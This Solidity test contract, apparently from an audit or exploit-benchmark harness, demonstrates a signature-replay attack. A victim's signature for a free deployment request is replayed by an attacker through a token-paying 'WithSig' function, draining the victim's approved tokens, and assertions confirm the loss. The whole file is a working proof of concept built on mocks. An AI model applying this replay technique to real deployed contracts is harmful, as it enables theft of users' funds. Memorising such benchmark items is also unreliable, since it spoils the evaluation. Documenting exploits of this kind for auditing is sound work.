// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_580_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);

        // Admin enables payment token and sets create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves exactly the normal protocol cost.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        // Register balances before the attack moves funds.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("replay-project");
        string memory proposal = "base64Proposal";
        string memory url = "serverURL";

        // Victim signs a deployment-request digest (intended for free request).
        bytes memory sig = _sign(pid, proposal, url);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker replays the signature through the token-payment WithSig path.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), url, address(mockToken), sig
        );

        uint256 afterBal = mockToken.balanceOf(victim);
        assertLt(afterBal, beforeBal, "victim should lose tokens");
        assertEq(beforeBal - afterBal, 100e18, "victim lost create-agent cost");
    }

    function _sign(bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
